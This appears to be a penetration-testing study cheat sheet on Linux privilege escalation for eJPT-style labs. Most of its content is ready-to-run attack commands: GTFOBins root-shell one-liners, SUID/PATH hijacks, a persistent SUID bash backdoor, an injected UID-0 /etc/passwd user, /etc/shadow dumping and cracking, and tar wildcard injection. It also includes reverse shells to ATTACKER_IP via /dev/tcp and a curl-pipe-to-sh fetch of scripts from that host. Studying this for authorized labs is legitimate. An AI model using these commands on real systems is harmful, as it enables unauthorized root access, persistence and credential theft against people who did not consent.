# 06a — Privilege Escalation (Linux)

Privilege escalation means moving from a low-privilege shell to root. The process is always the same: **enumerate first, exploit second**. Work the categories top to bottom and feed every finding into GTFOBins or the Phase 2 vector that matches. Spend five minutes enumerating properly and the right vector usually becomes obvious.

> **Got a Meterpreter session?** Use `run post/multi/recon/local_exploit_suggester`. See [[11-CHEATSHEETS/metasploit_post]]. **Windows target?** See [[06b-PRIVESC-WINDOWS]]. **In a raw or web shell? Stabilise FIRST.** `sudo -l` and `su` need a real TTY — see [[05-POST-EXPLOITATION]]. If `su` returns "Authentication failure" with a password you _know_ is correct, suspect the missing TTY, not the password.

---

## Quick First Pass — run this block immediately

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
id                                          # groups: docker/lxd/disk/adm = often instant root
sudo -l                                     # NOPASSWD? → GTFOBins (sudo filter)
find / -type f -perm -04000 -ls 2>/dev/null # SUID → GTFOBins (suid filter) / strings triage
getcap -r / 2>/dev/null                     # capabilities → GTFOBins (capabilities filter)
cat /etc/crontab; ls -la /etc/cron.d/       # root cron on a writable/missing script?
systemctl list-timers --all                 # SYSTEMD TIMERS — scheduled jobs NOT in cron
uname -a                                     # kernel → searchsploit (last resort)
cat ~/.bash_history 2>/dev/null             # passwords typed as arguments
ls -la /opt /home /var/www 2>/dev/null      # non-standard scripts / files
```

Then work the categories below in order. Kick off the automated tool (linpeas) in the background and do the manual checks while it runs — **don't wait for it**.

---

## Phase 1 — Enumeration

### Automated Tools (Run First)

Run an automated tool at the start for broad coverage fast, then follow up with manual checks — **automated tools are not exhaustive** and miss context-specific findings. Which tool depends on what's on the target.

|Tool|Best For|Requirement|
|---|---|---|
|**linpeas**|Most comprehensive — misconfigs, credentials, CVEs, all in one|`bash` (no Python needed)|
|**LinEnum**|Clean readable report — good when you want structured output|`bash`|
|**LES (Linux Exploit Suggester)**|Kernel CVE matching only — focused output|`bash`|
|**lse.sh (Linux Smart Enumeration)**|Adjustable verbosity — start quiet, drill into detail|`bash`|
|**linuxprivchecker**|Flags issues inline as it finds them|Python|
|**pspy**|Process monitor — catches scheduled/hidden jobs (see its own section)|none (no root needed)|

> **Which to use:** Start with **linpeas** — it covers the most ground and works with bash alone. Run **LES** separately if you only want kernel-CVE suggestions without the noise. Use **pspy** when something is clearly scheduled but nothing shows in cron.

```bash
# ── ATTACKER MACHINE — serve the tools ────────────────────────
python3 -m http.server 80

# ── TARGET MACHINE — download and run linpeas ─────────────────
wget http://ATTACKER_IP/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh | tee /tmp/lp.txt          # ALWAYS tee — output won't fit the console
# or pipe straight from the web (nothing written to disk):
curl http://ATTACKER_IP/linpeas.sh | sh

# Read it back by section instead of scrolling:
grep -a -A15 "Cron jobs"  /tmp/lp.txt
grep -a -iA3 "password"   /tmp/lp.txt
grep -a -E "95%|99%|NOPASSWD|writable" /tmp/lp.txt
```

> **linpeas notices that aren't errors:** a line like _"regexes for API keys aren't activated, use -r"_ is a **feature notice**, not a failure — it usually means the scan is nearly done. Ignore it. **Kernel-CVE lists are heuristic** — "version below fixed" ≠ exploitable (could be back-patched, module disabled, wrong arch). Treat kernel findings as a **last resort**.

Other tools, briefly:

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
/tmp/LinEnum.sh -t          # LinEnum, thorough — clean top-to-bottom report
/tmp/les.sh                 # LES — matches kernel against known CVEs only
/tmp/lse.sh -l1             # lse.sh — level 1 (quiet=0, verbose=2)
python3 /tmp/linuxprivchecker.py
```

### Interpreting linpeas Output — What to Act On

linpeas prints a lot; the skill is separating vectors from noise. It colour-codes by likelihood:

|Colour|Meaning|Action|
|---|---|---|
|**Red background / yellow text**|95–99% a privesc vector|Check this **FIRST** — almost always exploitable|
|**Red text**|Interesting, likely useful|Investigate|
|**Yellow / green text**|Informational|Note it, come back if stuck|

The bright red-on-yellow highlights are what linpeas itself rates high-confidence. Start there, then work outward. linpeas also prints CVE numbers next to vulnerable versions — paste those straight into searchsploit.

### Turning a Finding Into an Exploit — Decision Process

For each notable finding, ask these in order. A "yes" path is your vector.

**1. Sudo rights (`sudo -l`)**

```
Is a binary listed?
  → In GTFOBins under "sudo"? → run the command → root. DONE.
  → Not listed? → can it read/write files or run other commands? (e.g. sudo to a script you can edit)
  → NOPASSWD present? → even better, no password needed.
```

**2. SUID binaries (`find / -perm -u=s`)**

```
Is there a NON-standard SUID binary? (ignore the default set — see the field note under Filesystem)
  → Known tool (vim, find, nmap…)? → GTFOBins "suid" → run with -p → root. DONE.
  → Custom/unknown binary? → run `strings` on it → what program does it call, and HOW?
        · bare command name (no slash)          → PATH hijack (§5)
        · a writable file next to the binary     → overwrite that file
        · a full absolute path you can write     → overwrite it
        · a full absolute path you CANNOT write  → check args / LD_* / move on
```

**3. Capabilities (`getcap -r /`)**

```
Any binary with cap_setuid / cap_dac_override / cap_dac_read_search (and +ep)?
  → cap_setuid → GTFOBins "capabilities" → root. DONE.
  → cap_dac_read_search → read any file (e.g. /etc/shadow).
```

**4. Scheduled jobs — cron AND systemd timers**

```
Root cron running a script?
  → Writable script (incl. GROUP-writable)? → append payload → wait → root. DONE.
  → Script missing / no full path? → drop it in a writable PATH dir → root.
  → Wildcard with tar/rsync/7z? → wildcard injection (GTFOBins).
Nothing in cron but something is clearly scheduled?
  → `systemctl list-timers --all` + pspy → find the real ExecStart script.
  → Re-executed each tick + writable? → append payload → root.
  → Long-running daemon? → won't re-read your edit; needs a restart you probably can't force.
```

**5. Kernel version (linpeas top / LES)**

```
CVE flagged for the kernel, exposure "probable"/"highly probable"?
  → Try it — but LAST (after 1–4), kernel exploits can crash the box.
```

**6. Credentials found (configs, history, DB, process args)**

```
Password in a config file, history, or process?
  → Test it against: su root, su <user>, SSH, sudo -l. Reuse is extremely common.
```

### The Core Question for Any Finding

> **"Does this let me run a command, read a file, or write a file as root — and can I actually satisfy its requirements?"**

A finding is only a vector if you can _act_ on it:

- A SUID binary not in GTFOBins that calls nothing hijackable (and nothing writable) → **not a vector, move on**
- A root cron job running a script you **can't** write to → **not a vector, move on**
- A kernel CVE needing `gcc` on a box with no compiler → **compile elsewhere or move on**
- A world-writable **daemon** script you can't trigger a restart of → **often not a vector, move on**

Don't sink time into a finding you can't action. Work the high-confidence highlights top to bottom and move on the moment a requirement isn't satisfiable.

---

### User Enumeration

```bash
# ── TARGET MACHINE ────────────────────────────────────────────

id                              # ← MOST IMPORTANT. Groups map straight to paths:
                                #   docker / lxd = instant root · disk = read raw disk
                                #   adm = read logs · sudo = sudo access
id <otheruser>

sudo -l                         # what can I run as root? → GTFOBins (sudo filter)
                                # (ALL) NOPASSWD: /usr/bin/vim → run vim as root

env                             # creds / API keys / writable PATH dirs
cat ~/.bash_history ~/.zsh_history 2>/dev/null
cat /home/*/.bash_history 2>/dev/null

cat /etc/passwd                                             # all users
cat /etc/passwd | grep -vE "nologin|false" | cut -d: -f1    # real (login) users only

cat /etc/shadow 2>/dev/null     # needs root, but always try
ls -la /home/*/                 # other users' files
find /home -name id_rsa -o -name ".ssh" 2>/dev/null
```

> **`id` first, always** — groups tell you instantly what exists. `docker`/`lxd` = instant root, `disk` = read the raw disk (dump `/etc/shadow`), `adm` = read logs. **Credential reuse is the whole game on chain boxes.** Any password you find → try it against `su root`, `su <user>`, SSH, and `sudo -l`. **App-admin ≠ system-root.** A database row or web login with `role=admin` means nothing at the OS level. Keep the two buckets separate. **`sudo -l` with no password available = that path is closed.** Don't guess at passwords.

---

### Operating System Enumeration

```bash
# ── TARGET MACHINE ────────────────────────────────────────────

hostname                        # role hint (DC01, SQL-PROD-01…)
uname -a; cat /proc/version     # kernel → searchsploit (last resort)
cat /etc/os-release             # distro / version
dpkg -l | grep -iE "sudo|php|apache|nginx|mysql"   # vulnerable versions (rpm -qa on RedHat)
ps aux; ps axjf                 # root processes running scripts (axjf = tree view)

# ── CRON — check ALL locations ────────────────────────────────
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.hourly/ /etc/cron.daily/ /etc/cron.weekly/
ls -la /var/spool/cron/crontabs/
crontab -l
for f in /etc/cron.d/*; do echo "== $f =="; cat "$f"; done

# ── SYSTEMD TIMERS — scheduled jobs that are NOT in cron ──────
systemctl list-timers --all
systemctl cat <unit>.service    # read ExecStart= → the REAL path root runs
grep -rl 'scriptname' /etc/systemd/ /lib/systemd/ 2>/dev/null
```

Reading a cron line — `* * * * * root /home/john/backup.sh` — runs `backup.sh` as **root** every minute. Writable script = you control what root executes. Fields are `min hour day month weekday USER COMMAND`.

> **[FIELD NOTE] Empty crontab does NOT mean no scheduled job.** If a file or log updates on a schedule but `/etc/crontab` and `/etc/cron.d/*` are empty, the scheduler is almost certainly a **systemd timer** (or a long-running service). Always run `systemctl list-timers --all` **and** `pspy64`. The unit's `ExecStart=` line gives the exact script path — which may differ from a same-named copy elsewhere, so don't edit the wrong file.

---

### Network Enumeration

```bash
# ── TARGET MACHINE ────────────────────────────────────────────

ip a; ip route                  # extra interfaces = pivot; docker0 = containers present
ss -tulpn                       # listening ports (netstat -tulpn on older systems)
                                # services on 127.0.0.1 = your opportunity
cat /etc/hosts /etc/resolv.conf # internal hostnames / DNS (AD hint → see [[09-ACTIVE-DIRECTORY]])
arp -a; ip neigh                # recently contacted hosts = pivot candidates
```

> **Services bound to 127.0.0.1** (DB, redis, admin panel) aren't reachable from outside — but YOU are inside. Default creds and unauth access are common. Port-forward to reach them from your box. See [[08-PIVOTING]].

---

### Filesystem Enumeration

```bash
# ── TARGET MACHINE ────────────────────────────────────────────

# SUID (runs as the file OWNER, usually root) — the top Linux vector
find / -type f -perm -04000 -ls 2>/dev/null   # -04000 catches SUID+SGID; -ls shows owner
find / -perm -u=s -type f 2>/dev/null          # shorter, same idea
# SGID (runs as the file GROUP)
find / -perm -g=s -type f 2>/dev/null

# CAPABILITIES — invisible to the SUID search, a SEPARATE check
getcap -r / 2>/dev/null

# WRITABLE things root might run or read (skip pseudo-filesystems)
find / -writable -type f 2>/dev/null | grep -vE "/proc|/sys|/run|/dev|/tmp"
find / -writable -type d 2>/dev/null | grep -vE "/proc|/sys|/run|/dev|/tmp"

# SECRETS / interesting files — non-standard scripts live in /opt
ls -la /opt/ /var/www/html/ /home/
find / -name "*.conf" -o -name ".env" -o -name "*.bak" 2>/dev/null
find / -name "config.php" 2>/dev/null | xargs grep -i "pass\|secret" 2>/dev/null
find / -name "id_rsa" 2>/dev/null
find / -name "*flag*" -o -name "*TryHackMe*" 2>/dev/null

# recently modified (after your exploit) / large files
find / -mmin -5 2>/dev/null; find / -size +50M 2>/dev/null
```

> **[FIELD NOTE] Ignore the DEFAULT SUID/caps set — don't waste time on it.** Standard SUID (safe): `passwd, sudo, su, mount, umount, chsh, chfn, newgrp, gpasswd, fusermount3, ssh-keysign, polkit-agent-helper-1, dbus-daemon-launch-helper`, anything under `/snap/`. (`pkexec` is standard too — but check for **PwnKit / CVE-2021-4034**.) Standard caps (safe): `ping`/`mtr-packet` (`cap_net_raw`), `gst-ptp-helper`, `snap-confine`. **Only investigate non-standard names** in `/home`, `/opt`, `/usr/local/bin`, or a binary you don't recognise — and only `cap_setuid` / `cap_dac_*` with `+ep`.

> **[FIELD NOTE] Group-writable counts.** `-rwxrwxr-- root:devops` is writable by anyone in the `devops` group — check `id`. Don't only grep for `rwxrwxrwx`; a group-writable root script is the actual vector on many boxes and is easy to overlook.

> **[FIELD NOTE] Stock `sessionclean` is NOT a vector.** The Debian/Ubuntu PHP session-cleanup cron uses `find … -exec … \;` / `-delete` safely, with the path taken from php.ini (not attacker-controlled). Only a _modified_ copy is exploitable — don't chase it on sight.

> **General:** always append `2>/dev/null` to `find` (permission-denied errors bury the output), and use `ls -la` not `ls` (dotfiles like `.env`, `.secret.txt` are invisible without `-a`).

---

## GTFOBins — the Lookup for Sudo / SUID / Capability Findings

`https://gtfobins.github.io` — the essential reference for privesc via known binaries. For any binary from `sudo -l`, the SUID search, or `getcap`, search its name and click the filter that matches how you found it.

|Filter|Use when the binary came from…|
|---|---|
|`sudo`|`sudo -l` output|
|`suid`|`find … -perm -u=s`|
|`capabilities`|`getcap -r /`|
|`file-read`|you can only read files (grab `/etc/shadow`)|
|`file-write`|you can only write files (add a root user to `/etc/passwd`)|
|`shell`|the binary can spawn a shell|

**Workflow:** find binary → search its name → click the matching filter → copy the exact command → root.

```bash
# ── TARGET MACHINE — common one-liners ────────────────────────

# sudo
sudo vim -c ':!/bin/bash'
sudo find . -exec /bin/bash \; -quit
sudo awk 'BEGIN {system("/bin/bash")}'
sudo less /etc/passwd            # then type: !bash
sudo env /bin/bash

# SUID (note the -p to preserve euid=root)
./find . -exec /bin/sh -p \; -quit
python3 -c 'import os; os.execl("/bin/sh","sh","-p")'
./env /bin/sh -p

# capabilities (cap_setuid)
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
./vim -c ':py3 import os; os.setuid(0); os.execl("/bin/sh","sh","-c","reset; exec sh")'

# tar wildcard abuse (when a root cron runs `tar *` in a writable dir)
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=bash shell.sh"
```

---

## Phase 2 — Exploitation Vectors

### 1. Sudo Abuse

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
sudo -l                          # (ALL) NOPASSWD: /usr/bin/vim
# → look that binary up in GTFOBins under the "sudo" filter → run it → root
```

NOPASSWD = no password needed. Sudo access to a script _you can edit_, or to a binary that reads/writes files, is also a win even if it's not a textbook GTFOBins entry.

---

### 2. SUID Abuse

SUID (Set User ID) — a binary with the SUID bit set runs with the **file owner's** privileges (usually root), no matter who launches it. It shows as `-rwsr-xr-x` in `ls -la` (the `s` sits where the owner's execute `x` would be).

```bash
# ── TARGET MACHINE — find them ────────────────────────────────
find / -type f -perm -04000 -ls 2>/dev/null     # -ls shows the owner column
```

Exploiting a SUID binary is a four-step triage. Steps 1–2 catch the easy wins; step 3 (`strings`) is what you do for a **custom** binary, and it's the step people skip.

#### Step 1 — Standard binary or custom one?

Ignore the default set (`passwd`, `su`, `mount`, `chsh`… — see the field note under Filesystem). The vector is a **non-standard** SUID binary living in `/home`, `/opt`, `/usr/local/bin`, or any name you don't recognise. Custom names like `welcome`, `backup`, `run`, `greetings`, `admin` are the good red flags.

#### Step 2 — Known tool? Go straight to GTFOBins.

If it's a recognised program (vim, find, nmap, cp, nano, python, env…), search it on GTFOBins under the **suid** filter and copy the one-liner. Note the `-p` — it preserves the root euid.

```bash
./find . -exec /bin/sh -p \; -quit
./vim  -c ':!/bin/sh -p'
./env  /bin/sh -p
python3 -c 'import os; os.execl("/bin/sh","sh","-p")'
```

#### Step 3 — Custom/unknown binary? Run `strings` to see what it calls.

**This is the key step.** A custom SUID binary almost always shells out to another program via `system()` or one of the `exec*()` calls. `strings` prints the human-readable text baked into the binary — including the imported function names and the **command string** it runs. _How_ that command is written decides your entire exploit.

```bash
strings /home/user/welcome                                   # full dump
strings /home/user/welcome | grep -iE 'system|exec|setuid|/bin|/usr|sh'   # focus it
```

Two things to read out of the output:

- **Imports** — `system` (it runs a shell command) and `setuid` (it elevates to root _before_ running that command — a good sign your resulting shell is real root, not a dropped one).
- **The command string** — the name of the program it invokes. There are three sub-cases, and they map to three different exploits:

|What `strings` shows|How the program is invoked|Your exploit|
|---|---|---|
|A **bare command name**, no slash — e.g. `greetings`, `backup`, `id`|`system()` resolves it through **`$PATH`**|**PATH hijack** — plant your own copy earlier in `$PATH` (see §5)|
|A **bare name that also exists as a writable file next to the binary** — e.g. a `greetings` file in the same dir you can write|It runs that local file|**Overwrite the callee** with your payload|
|A **full absolute path** — e.g. `/usr/bin/backup`, `/opt/app/run.sh`|It runs exactly that file|Vector **only if you can write it** (`ls -la` the path); otherwise check args / `LD_*` / move on|

Confirm which case you're in before choosing:

```bash
strings /home/user/welcome | grep -i greet     # is the name bare, or a full /path?
strings /home/user/welcome | grep -i /home     # any absolute path baked in?
ls -la /home/user/greetings                     # is the callee writable / next to the binary?
```

#### Step 4 — Exploit the case you found.

**Case A — bare name → PATH hijack.** Put a writable dir first in `$PATH`, drop a fake with the exact name `strings` showed:

```bash
cd /tmp
echo '/bin/bash -p' > greetings          # name = the exact string from `strings`
chmod +x greetings
export PATH=/tmp:$PATH                    # YOUR dir first, so it's found before the real one
/home/user/welcome                        # SUID-root calls greetings → finds yours → root
id                                        # expect uid=0(root)
```

**Case B — it runs a writable file next to it → overwrite that file.** Simpler and doesn't touch `$PATH`; this is what works when the real callee sits right beside the SUID binary:

```bash
cd /home/user
cp /bin/bash greetings                    # replace the real callee with a copy of bash
# — or, to force privileges explicitly, use a wrapper instead of a bare bash copy:
printf '#!/bin/bash\n/bin/bash -p\n' > greetings && chmod +x greetings
./welcome                                 # SUID-root runs greetings → your bash → root
id                                        # expect uid=0(root)
```

> **Why one method can work where the other seems to fail:** if the binary finds a **local** `greetings` next to itself (Case B) before your `$PATH` entry is ever consulted, editing `$PATH` alone won't matter — you have to overwrite the local file. Conversely, if there is no local copy, PATH hijack is the move. When unsure, do the `strings … | grep /home` and `ls -la` checks above; if it's ambiguous, **overwriting the local callee is the more reliable of the two.**

**Path 2 — read/write as root instead of popping a shell.** If the SUID binary is a _file tool_ (nano, cp, tee, dd, cat…) rather than something that spawns a shell, use it to read or write a root-only file:

```bash
# READ a hash to crack offline
nano /etc/shadow                          # copy the root hash out → crack (see below)

# WRITE a brand-new UID-0 user into /etc/passwd
openssl passwd -1 -salt X pass123         # generate a crypt hash
# append this line to /etc/passwd  (UID/GID 0 = root):
#   hacker:$1$X$<hash>:0:0:root:/root:/bin/bash
su hacker                                  # password: pass123 → id → uid=0
```

```bash
# ── ATTACKER MACHINE — crack a dumped /etc/shadow ─────────────
unshadow passwd.txt shadow.txt > hashes.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt   # (see [[11-CHEATSHEETS/johntheripper]])
hashcat -m 1800 hashes.txt /usr/share/wordlists/rockyou.txt   # 1800 = sha512crypt
```

#### The two things people get wrong on SUID

> **`-p`, every time.** `bash` and `dash` **drop privileges** when the real UID ≠ effective UID (exactly the SUID situation) unless you pass `-p`. Without it you'll get your own `uid=1000` back and think the exploit failed. `sh -p`, `bash -p`, and `/bin/bash -p` all preserve the elevated euid — that's why every GTFOBins suid one-liner has it.

> **`uid=0(root)` is the win — read `id` correctly.** After exploiting you may see `uid=0(root) gid=1000(user) groups=1000(user)` and a prompt that still says `[user@host]`. That **is** root — `uid=0` is all that matters; the group and the cosmetic prompt don't change it. If a later command still says "permission denied" despite `uid=0`, spawn a clean shell with `/bin/bash -p` and re-check `id`.

> **[WORKED EXAMPLE — the `welcome` / `greetings` pattern.** A SUID-root `welcome` in `/home/user`; `strings welcome` shows the imports `setuid` + `system` and the bare string `greetings` (no path), with a real root-owned `greetings` sitting in the same dir. That's simultaneously Case A and Case B. Both land root: PATH-hijack a `/tmp/greetings` **or** `cp /bin/bash /home/user/greetings` then `./welcome`. Result: `uid=0(root)` → `cat /root/flag.txt`.]

---

### 3. Cron Abuse

System-wide cron jobs often run as root. A root cron running a script you can modify — or referencing a script that doesn't exist yet — is a hijack.

```bash
# ── TARGET MACHINE — writable script ──────────────────────────
ls -la /path/script.sh                           # writable? (incl. GROUP write — see field note)
echo 'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash' >> /path/script.sh
# wait one interval, then:
/tmp/rootbash -p                                 # -p CRITICAL — preserves euid=0
```

```bash
# ── TARGET MACHINE — missing script (cron calls it with no full path) ──
grep "^PATH" /etc/crontab                         # find a writable dir in PATH
cat > /home/user/antivirus.sh << 'EOF'
#!/bin/bash
bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"
EOF
chmod +x /home/user/antivirus.sh                 # start `nc -lvnp 4444` on attacker first
```

> **[FIELD NOTE] Canary first — confirm you're editing the file root RUNS:**
> 
> ```bash
> echo 'touch /tmp/canary_$(date +%s)' >> /path/script.sh
> # wait one interval — no /tmp/canary_* appeared? → wrong copy → use pspy to find the real path
> ```

---

### 4. systemd Timer / Service Abuse

The modern replacement for cron — and a vector the classic checklists miss. Two sub-cases that behave **very differently**:

- **Timer or cron that RE-EXECUTES a script each run** → edit the script; it fires on the next tick. **Easy — prefer this.** (e.g. a `health_report.sh` run every 60s by a timer, group-writable → append the SUID-bash payload → `/tmp/rootbash -p`.)
- **Long-running `Type=simple` daemon (`while true`)** → the process holds the OLD code in memory and will **not** re-read your edit. It needs a restart — but `systemctl restart <svc>` as non-root triggers a **polkit password prompt you can't satisfy**, and you can't `kill` a root PID. So a world-writable _daemon_ script is often **not** trivially exploitable. Only viable if `Restart=always` **and** you can make it exit.

```bash
# ── TARGET MACHINE — find the real script, then abuse it ──────
systemctl list-timers --all
systemctl cat <unit>.service      # ExecStart= is the exact path root runs

# Payload — append to the writable, RE-EXECUTED script:
echo 'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash' >> script.sh   # → /tmp/rootbash -p
# or a reverse shell (wrap /dev/tcp in bash -c!):
echo 'bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"' >> script.sh
```

> **`/tmp` mounted `noexec`?** The SUID-bash-in-`/tmp` trick won't run (`mount | grep /tmp` to check). Use the reverse-shell payload instead, or drop `rootbash` somewhere executable.

---

### 5. PATH Hijacking

A SUID binary (or root script) that calls another program **without a full path** searches `$PATH` in order. Put a writable dir first, plant a fake binary, and it runs as root. (This is **Case A** of the SUID triage in §2 — use it when `strings` shows a bare command name and there is no writable local copy to overwrite.)

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
strings /path/suid | grep -v "^/" | grep -v lib   # sees e.g. 'backup' with no leading /
export PATH=/tmp:$PATH
echo '/bin/bash -p' > /tmp/backup && chmod +x /tmp/backup
./suid                                             # runs your /tmp/backup as root → whoami
```

> The `-p` on bash matters — without it bash drops privileges on an EUID/UID mismatch; `-p` preserves the SUID root.

---

### 6. Capabilities

Capabilities grant specific root-like powers without full root, and are **invisible to `find -perm -u=s`** — `getcap` is a separate check.

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
getcap -r / 2>/dev/null           # e.g. /usr/bin/python3 = cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
# other binaries → GTFOBins "capabilities" filter
```

|Capability|What It Allows|
|---|---|
|`cap_setuid`|Change UID to root → instant root|
|`cap_dac_read_search`|Read any file (e.g. `/etc/shadow`) — bypass read perms|
|`cap_dac_override`|Bypass file read/write/execute permission checks|
|`cap_sys_admin`|Many admin operations — very powerful|

---

### 7. NFS (no_root_squash)

An NFS share exported with `no_root_squash` trusts root on the **attacker** as root on the share — so you create a SUID-root binary there and run it on the target.

```bash
# ── TARGET MACHINE — check the export ─────────────────────────
cat /etc/exports                  # look for no_root_squash on a writable share

# ── ATTACKER MACHINE (as root) — build the SUID payload ───────
showmount -e <target_ip>
mkdir /tmp/nfs && mount -o rw <target_ip>:/tmp /tmp/nfs && cd /tmp/nfs
printf 'int main(){setgid(0);setuid(0);system("/bin/bash");}' > x.c
gcc x.c -o x -w -static && chmod +s x             # root-owned SUID binary

# ── TARGET MACHINE — run it ───────────────────────────────────
/tmp/x                                            # runs as root → whoami
```

---

### 8. Kernel / Public Exploits — LAST RESORT

Misconfig privesc abuses software that works as designed but was set up poorly. Public exploits abuse a **bug in the software itself** (a CVE with published PoC code).

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
searchsploit linux kernel <ver>   # or: searchsploit pkexec  → PwnKit
searchsploit -m exploits/linux/local/12345.c    # copy it locally, then READ it

# Common kernel/local exploits worth knowing:
# DirtyCOW   CVE-2016-5195  (kernel < 4.8.3)
# PwnKit     CVE-2021-4034  (polkit pkexec — extremely widespread)
# DirtyPipe  CVE-2022-0847  (kernel 5.8–5.16.11)
```

```bash
# ── TARGET MACHINE — transfer, compile, run ───────────────────
wget http://ATTACKER_IP/exploit.c -O /tmp/e.c
which gcc                                         # compiler present?
gcc /tmp/e.c -o /tmp/e -w -static && /tmp/e       # -static avoids library issues
```

> **READ before running — kernel LPE can crash the box.** Version match ≠ exploitable (back-patched, module off, wrong arch). Exhaust vectors 1–7 first.

---

## pspy — Watching Scheduled / Hidden Processes

Automated tools capture a **snapshot**; they miss short-lived jobs that start and exit between polls. pspy sets `inotify` watches and scans `/proc` the instant activity fires, so it catches even millisecond-long root processes — and shows the **exact path** root runs (so you don't edit the wrong copy).

**Run it when:** the crontab is empty but something's clearly scheduled, the scheduler is a **systemd timer**, or linpeas hints at cron without naming the job.

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
wget http://ATTACKER_IP/pspy64 -O /tmp/pspy64 && chmod +x /tmp/pspy64
/tmp/pspy64                       # watch 2–5 min; UID=0 = root
# CMD: UID=0 PID=1937 | /bin/bash /opt/monitoring/health_report.sh   ← real path + interval
```

Once you spot a `UID=0` process running a script, `ls -la` it. Writable (including group-writable)? Append the SUID-bash or reverse-shell payload and wait for the next run. Use the **canary** trick above to confirm you edited the copy that actually runs.

---

## Quick Reference — Run in This Order

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
id                                          # 1. Groups? docker/lxd/disk = instant root
sudo -l                                     # 2. NOPASSWD? → GTFOBins (sudo)
find / -type f -perm -04000 -ls 2>/dev/null # 3. SUID? → GTFOBins (suid) / strings triage
getcap -r / 2>/dev/null                     # 4. Capabilities? → GTFOBins (capabilities)
cat /etc/crontab; ls -la /etc/cron.d/       # 5. Root cron on writable/missing script?
systemctl list-timers --all                 # 6. Systemd timers (jobs NOT in cron)
uname -a                                    # 7. Kernel → searchsploit (last resort)
cat /etc/passwd; cat ~/.bash_history        # 8. Users? Passwords in history?
env; echo $PATH                             # 9. Writable PATH dirs?
cat /etc/exports 2>/dev/null                # 10. NFS no_root_squash?
ls -la /opt /var/www /home                   # 11. Non-standard scripts/files?
# 12. In parallel: /tmp/linpeas.sh | tee /tmp/lp.txt   ·   /tmp/pspy64
```

---

## SUID Triage — At a Glance

```
find / -perm -u=s          → any NON-standard binary?
   │
   ├─ standard set (passwd, su, mount…)          → ignore, move on
   │
   ├─ known tool (vim, find, nmap, cp, python…)  → GTFOBins "suid" → run with -p → root
   │
   └─ custom / unknown  → strings <binary> | grep -iE 'system|exec|setuid|/bin|sh'
          │
          ├─ bare command name, no slash          → PATH hijack (§5)
          │        export PATH=/tmp:$PATH; echo '/bin/bash -p' > /tmp/NAME; chmod +x; ./suid
          │
          ├─ writable file next to the binary     → overwrite the callee
          │        cp /bin/bash ./NAME   (or wrapper: printf '#!/bin/bash\n/bin/bash -p\n')
          │
          ├─ absolute path you CAN write          → overwrite that file
          │
          └─ absolute path you CANNOT write       → check args / LD_PRELOAD / LD_LIBRARY_PATH / move on

   file tool (nano/cp/tee/dd) instead of a shell  → read /etc/shadow  OR  write UID-0 line into /etc/passwd
```

---

## eJPT Tips

- **`id` then `sudo -l` first.** A group (docker/lxd/disk) or a NOPASSWD entry ends many boxes in two minutes.
- **Stabilise before `sudo`/`su`** — they need a TTY. "Authentication failure" with the right password usually means a raw shell, not a wrong password.
- **SUID + GTFOBins** covers a huge share of labs — and **ignore the default SUID/caps set** so you don't burn time on `passwd`/`ping`.
- **On a custom SUID binary, run `strings` before anything else.** The way it calls its helper (bare name vs. local writable file vs. absolute path) picks your exploit for you — PATH hijack, overwrite-the-callee, or move on.
- **`-p`, always** — `bash`/`sh` drop privileges on an EUID/UID mismatch without it. `uid=0(root)` is the win even if `gid=` and the prompt still say your user.
- **Empty crontab ≠ no job** — always run `systemctl list-timers --all` **and** pspy. Systemd timers are the vector the old checklists miss.
- **Re-executing timer/cron beats a long-running daemon** — a daemon holds old code in memory and won't re-read your edit; restarting it is usually blocked by polkit.
- **Group-writable counts** — `root:<yourgroup>` on a root-run script is a full vector.
- **Canary before you wait** — confirm root runs the exact copy you edited before wasting an interval.
- **`/tmp/rootbash -p`, never without `-p`** — and if `/tmp` is `noexec`, use a reverse shell instead.
- **Credential reuse** — test every found password against `su`, SSH, and `sudo -l`. App-admin ≠ OS root.
- **linpeas: tee it, read by section, and its "-r" line is a notice not an error.** Red-on-yellow = check first.
- **Kernel exploits last** — heuristic and can crash the box. Exhaust sudo/SUID/cron/timers/capabilities/NFS first.
- **`2>/dev/null` on all `find`; `ls -la` not `ls`.**